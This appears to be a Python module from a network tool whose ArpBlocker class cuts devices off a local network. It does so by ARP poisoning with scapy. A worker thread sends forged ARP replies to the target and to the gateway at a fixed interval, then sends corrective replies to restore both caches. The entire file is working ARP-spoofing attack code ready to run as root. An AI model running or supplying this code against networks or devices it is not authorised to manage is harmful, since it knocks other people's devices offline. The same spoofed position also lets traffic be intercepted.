import ipaddress
import threading
import time

from scapy.all import ARP, Ether, getmacbyip, sendp

from . import scanner


class BlockError(Exception):
    pass


class ArpBlocker:
    def __init__(self, interval=1.0, restore_rounds=5):
        self._interval = interval
        self._restore_rounds = restore_rounds
        self._blocks = {}
        self._guard = threading.Lock()

    def blocked(self):
        with self._guard:
            return {ip: {"since": block["since"]} for ip, block in self._blocks.items()}

    def start(self, ip, mac=None):
        info = scanner.get_network_info()
        info.pop("_hosts", None)

        if not info["is_root"]:
            raise BlockError("Active blocking requires root. Restart the app with sudo.")
        if ip == info["ip"]:
            raise BlockError("You cannot block this computer.")
        if ip == info["gateway"]:
            raise BlockError("You cannot block the gateway/router.")
        if not info["gateway"]:
            raise BlockError("Could not detect the gateway address.")

        try:
            address = ipaddress.IPv4Address(ip)
        except ValueError:
            raise BlockError("Invalid IP address.") from None

        network = ipaddress.IPv4Network(info["cidr"], strict=False)
        if address not in network:
            raise BlockError("That device is not on this network.")

        with self._guard:
            if ip in self._blocks:
                raise BlockError("That device is already blocked.")

        target_mac = mac or getmacbyip(ip)
        if not target_mac:
            raise BlockError("Could not find that device on the network. Is it still online?")
        target_mac = target_mac.lower()

        gateway_mac = getmacbyip(info["gateway"])
        if not gateway_mac:
            raise BlockError("Could not resolve the gateway MAC address.")

        stop = threading.Event()
        thread = threading.Thread(
            target=self._worker,
            args=(ip, target_mac.lower(), info["gateway"], gateway_mac.lower(), info["interface"], info["mac"], stop),
            daemon=True,
            name=f"block-{ip}",
        )

        with self._guard:
            if ip in self._blocks:
                raise BlockError("That device is already blocked.")
            self._blocks[ip] = {"stop": stop, "thread": thread, "since": time.time()}
        thread.start()

    def unblock(self, ip):
        with self._guard:
            block = self._blocks.pop(ip, None)
        if not block:
            raise BlockError("That device is not blocked.")
        block["stop"].set()
        block["thread"].join(timeout=6)

    def stop_all(self):
        with self._guard:
            blocks = list(self._blocks.items())
            self._blocks.clear()
        for _, block in blocks:
            block["stop"].set()
        for _, block in blocks:
            block["thread"].join(timeout=6)

    def _worker(self, ip, target_mac, gateway_ip, gateway_mac, iface, my_mac, stop):
        poison_target = Ether(dst=target_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=my_mac, hwdst=target_mac, pdst=ip)
        poison_gateway = Ether(dst=gateway_mac) / ARP(op=2, psrc=ip, hwsrc=my_mac, hwdst=gateway_mac, pdst=gateway_ip)

        while not stop.is_set():
            try:
                sendp([poison_target, poison_gateway], iface=iface, verbose=False)
            except OSError:
                pass
            stop.wait(self._interval)

        self._restore(ip, target_mac, gateway_ip, gateway_mac, iface)

    def _restore(self, ip, target_mac, gateway_ip, gateway_mac, iface):
        heal_target = Ether(dst=target_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=gateway_mac, hwdst=target_mac, pdst=ip)
        heal_gateway = Ether(dst=gateway_mac) / ARP(op=2, psrc=ip, hwsrc=target_mac, hwdst=gateway_mac, pdst=gateway_ip)
        for _ in range(self._restore_rounds):
            try:
                sendp([heal_target, heal_gateway], iface=iface, verbose=False)
            except OSError:
                pass
            time.sleep(0.2)
